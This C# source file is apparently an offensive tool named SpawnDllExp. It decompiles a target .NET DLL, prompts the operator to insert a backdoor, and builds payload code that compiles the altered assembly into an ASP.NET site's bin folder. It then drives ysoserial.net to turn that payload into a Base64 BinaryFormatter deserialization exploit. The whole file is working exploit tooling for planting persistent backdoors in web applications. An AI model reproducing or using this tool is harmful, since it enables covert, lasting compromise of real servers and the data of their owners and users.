using System;
using System.CodeDom.Compiler;
using System.Collections.Generic;
using System.Configuration.Assemblies;
using System.Diagnostics;
using System.IO;
using System.Linq;
using System.Reflection.Metadata;
using System.Reflection.PortableExecutable;
using System.Runtime.InteropServices;
using System.Text;
using System.Threading.Tasks;
using ICSharpCode.Decompiler;
using ICSharpCode.Decompiler.CSharp;

namespace SpawnDllExp
{
    internal class Program
    {
        static void Main(string[] args)
        {
            Program p = new Program();
            if (args.Length != 0)
            {
                if (args[0] == "/d")
                {
                    string dllPath = args[1];
                    p.deCompile(dllPath);

                }
                else if (args[0] == "/g")
                {
                    p.generatePayload(args[1]);
                }
                else if (args[0] == "/t")
                {
                    string cscodestring = File.ReadAllText(args[1]);
                    p.tryCompile(cscodestring);
                }
            }
            else
            {
                Console.WriteLine("[/d dllPath] [/g targetFileName] [/t CSPath]");
                Console.WriteLine("/d Decompile Target Dll");
                Console.WriteLine("/g Generate Payload");
                Console.WriteLine("/t Try Compile File, To Test Changed File Can Be Compile");
            }
        }

        public void generatePayload(string targetFileName)
        {
            string payloadHead = "using System;\r\nusing System.CodeDom.Compiler;\r\nusing System.Collections.Generic;\r\nusing System.IO;\r\nusing System.Reflection;\r\nusing System.Runtime.InteropServices;\r\nusing System.Text;\r\nusing System.Web;\r\n\r\nnamespace G\r\n{\r\n    public class G\r\n    {\r\n        public G()\r\n        {";
            string payloadTail1 = "using (Microsoft.CSharp.CSharpCodeProvider cSharpCodeProvider = new Microsoft.CSharp.CSharpCodeProvider())\r\n            {\r\n                CompilerParameters compilerParameters = new CompilerParameters();\r\n                compilerParameters.GenerateInMemory = true;\r\n                compilerParameters.GenerateExecutable = false;\r\n                compilerParameters.CompilerOptions = \"/optimize\";\r\n                compilerParameters.IncludeDebugInformation = false;\r\n                compilerParameters.OutputAssembly = System.Web.HttpContext.Current.Server.MapPath(\"~\") + \"/bin/" + targetFileName + "\";\r\n";
            string payloadTail2 = "             HashSet<string> hash = new HashSet<string>();\r\n                List<string> list = new List<string>();\r\n                list.Add(System.Web.HttpContext.Current.Server.MapPath(\"~\") + \"/bin\");\r\n                list.Add(\"C:\\\\Windows\\\\Microsoft.NET\\\\assembly\\\\GAC_64\");\r\n                list.Add(\"C:\\\\Windows\\\\Microsoft.NET\\\\assembly\\\\GAC_MSIL\");\r\n                foreach (string path in list)\r\n                {\r\n                    DirectoryInfo directory = new DirectoryInfo(path);\r\n                    foreach (FileInfo file in directory.GetFiles(\"*.dll\", SearchOption.AllDirectories))\r\n                    {\r\n                        try\r\n                        {\r\n                            AssemblyName assemblyName = AssemblyName.GetAssemblyName(file.FullName);\r\n                            if (assemblyName.Name == \"mscorlib\")\r\n                            {\r\n                                continue;\r\n                            }\r\n                            if (!hash.Contains(assemblyName.Name))\r\n                            {\r\n                                hash.Add(assemblyName.Name);\r\n                                compilerParameters.ReferencedAssemblies.Add(file.FullName);\r\n                            }\r\n                        }\r\n                        catch { continue; }\r\n                    }\r\n                }\r\n                CompilerResults compilerResults = cSharpCodeProvider.CompileAssemblyFromSource(compilerParameters, s.ToArray());\r\n                if (compilerResults.Errors.HasErrors)\r\n                {\r\n                    StringBuilder stringBuilder2 = new StringBuilder();\r\n                    if (compilerResults.Errors != null)\r\n                    {\r\n                        foreach (object obj in compilerResults.Errors)\r\n                        {\r\n                            CompilerError compilerError = (CompilerError)obj;\r\n                            if (!compilerError.IsWarning)\r\n                            {\r\n                                stringBuilder2.Append(compilerError.ErrorText);\r\n                            }\r\n                        }\r\n                    }\r\n                }\r\n            }\r\n        }\r\n    }\r\n}";

            string payloadTail = payloadTail1 + payloadTail2;

            List<string> s = new List<string>();
            DirectoryInfo folder = new DirectoryInfo("./decompiled");
            using (FileStream fs = File.Create("./decompiled/payload.cs"))
            {
                var buffer = new UTF8Encoding(true).GetBytes(payloadHead);
                fs.Write(buffer, 0, buffer.Length);

                buffer = new UTF8Encoding(true).GetBytes("List<string> s = new List<string>();\n");
                fs.Write(buffer, 0, buffer.Length);
                buffer = new UTF8Encoding(true).GetBytes("StringBuilder stringBuilder = new StringBuilder();\n");
                fs.Write(buffer, 0, buffer.Length);


                foreach (FileInfo file in folder.GetFiles("Target.txt"))
                {
                    StringBuilder sb = new StringBuilder();
                    StreamReader streamReader = new StreamReader(file.FullName);
                    string line = streamReader.ReadLine();
                    while (line != null)
                    {
                        sb.Append(line + "\n");

                        var len = line.Length;
                        if (string.IsNullOrWhiteSpace(line) || line.Trim().StartsWith("//"))
                        {

                        }
                        else if (line[len - 1] == '"')
                        {
                            buffer = new UTF8Encoding(true).GetBytes("stringBuilder.Append(@\"" + line.Trim().Replace("\"", "\"\"") + " \");\n");
                            fs.Write(buffer, 0, buffer.Length);
                        }
                        else
                        {
                            buffer = new UTF8Encoding(true).GetBytes("stringBuilder.Append(@\"" + line.Trim().Replace("\"", "\"\"") + "\");\n");
                            fs.Write(buffer, 0, buffer.Length);
                        }
                        buffer = new UTF8Encoding(true).GetBytes("stringBuilder.Append('\\n');\n");
                        fs.Write(buffer, 0, buffer.Length);



                        line = streamReader.ReadLine();
                    }
                    s.Add(sb.ToString());

                    buffer = new UTF8Encoding(true).GetBytes("s.Add(stringBuilder.ToString());\n");
                    fs.Write(buffer, 0, buffer.Length);
                    buffer = new UTF8Encoding(true).GetBytes("stringBuilder.Clear();\n");
                    fs.Write(buffer, 0, buffer.Length);

                }
                buffer = new UTF8Encoding(true).GetBytes(payloadTail);
                fs.Write(buffer, 0, buffer.Length);
            }
            Console.WriteLine("[+]Generate To payload.cs");
            Console.WriteLine("[+]Generate Base64 BinaryFormatter Payload");

            File.Copy("./decompiled/payload.cs", "./payload.cs", true);

            Process process = new Process();
            process.StartInfo.CreateNoWindow = true;
            process.StartInfo.UseShellExecute = false;
            process.StartInfo.FileName = "powershell.exe";
            process.StartInfo.RedirectStandardError = true;
            process.StartInfo.RedirectStandardInput = true;
            process.StartInfo.RedirectStandardOutput = true;
            process.Start();
            process.StandardInput.WriteLine("./decompiled/yso.net/ysoserial.exe -f binaryformatter -g XamlAssemblyLoadFromFile -c \"./decompiled/payload.cs;./decompiled/yso.net/dlls/System.dll;./decompiled/yso.net/dlls/System.Web.dll;System.Core.dll\" -t; exit");
            process.StandardInput.AutoFlush = true;
            string b64Payload = process.StandardOutput.ReadLine();
            b64Payload = process.StandardOutput.ReadLine();
            b64Payload = process.StandardOutput.ReadLine();
            b64Payload = process.StandardOutput.ReadLine();
            b64Payload = process.StandardOutput.ReadLine();
            b64Payload = process.StandardOutput.ReadLine();
            b64Payload = process.StandardOutput.ReadLine();
            b64Payload = process.StandardOutput.ReadLine();
            Console.WriteLine(b64Payload);
            process.Close();
        }

        public void deCompile(string dllPath)
        {
            // string filepath = "./Try/TrySpawnDll.dll";
            string filepath = dllPath;

            var decompiler = new CSharpDecompiler(filepath, new DecompilerSettings(LanguageVersion.CSharp7));
            var csharpcode = decompiler.DecompileWholeModuleAsSingleFile();
            Directory.CreateDirectory("./decompiled");
            File.Create("./decompiled/Target.txt").Close();
            File.WriteAllText("./decompiled/Target.txt", csharpcode.ToString());
            Console.WriteLine("[+]Already write to ./decompiled/Target.txt, Please write backdoor on it");
        }

        public void tryCompile(string csharpcode)
        {
            using (Microsoft.CSharp.CSharpCodeProvider cSharpCodeProvider = new Microsoft.CSharp.CSharpCodeProvider())
            {
                CompilerParameters compilerParameters = new CompilerParameters();
                compilerParameters.GenerateInMemory = false;
                compilerParameters.GenerateExecutable = false;
                compilerParameters.CompilerOptions = "/optimize";
                compilerParameters.IncludeDebugInformation = false;
                compilerParameters.OutputAssembly = "./decompiled/tryCompile.dll";
                compilerParameters.ReferencedAssemblies.Add("System.dll");
                compilerParameters.ReferencedAssemblies.Add("System.Web.dll");
                compilerParameters.ReferencedAssemblies.Add("System.Web.Services.dll");
                compilerParameters.ReferencedAssemblies.Add("System.Web.Extensions.dll");
                compilerParameters.ReferencedAssemblies.Add("./decompiled/System.Web.Optimization.dll");
                compilerParameters.ReferencedAssemblies.Add("./decompiled/Microsoft.AspNet.FriendlyUrls.dll");
                //compilerParameters.ReferencedAssemblies.Add("./bin/Microsoft.ScriptManager.MSAjax.dll");
                //compilerParameters.ReferencedAssemblies.Add("./bin/Microsoft.ScriptManager.WebForms.dll");
                //compilerParameters.TempFiles = new TempFileCollection(System.Web.HttpContext.Current.Server.MapPath("~") + "Tmp", true);
                CompilerResults compilerResults = cSharpCodeProvider.CompileAssemblyFromSource(compilerParameters, csharpcode.ToString());
                if (compilerResults.Errors.HasErrors)
                {
                    StringBuilder stringBuilder2 = new StringBuilder();
                    if (compilerResults.Errors != null)
                    {
                        foreach (object obj in compilerResults.Errors)
                        {
                            CompilerError compilerError = (CompilerError)obj;
                            if (!compilerError.IsWarning)
                            {
                                stringBuilder2.Append(compilerError.ErrorText);
                            }
                        }
                    }
                    Console.WriteLine(stringBuilder2.ToString());
                }
            }
            Console.WriteLine("[+]Success To ./decompile/tryCompile.dll");
        }
    }
}
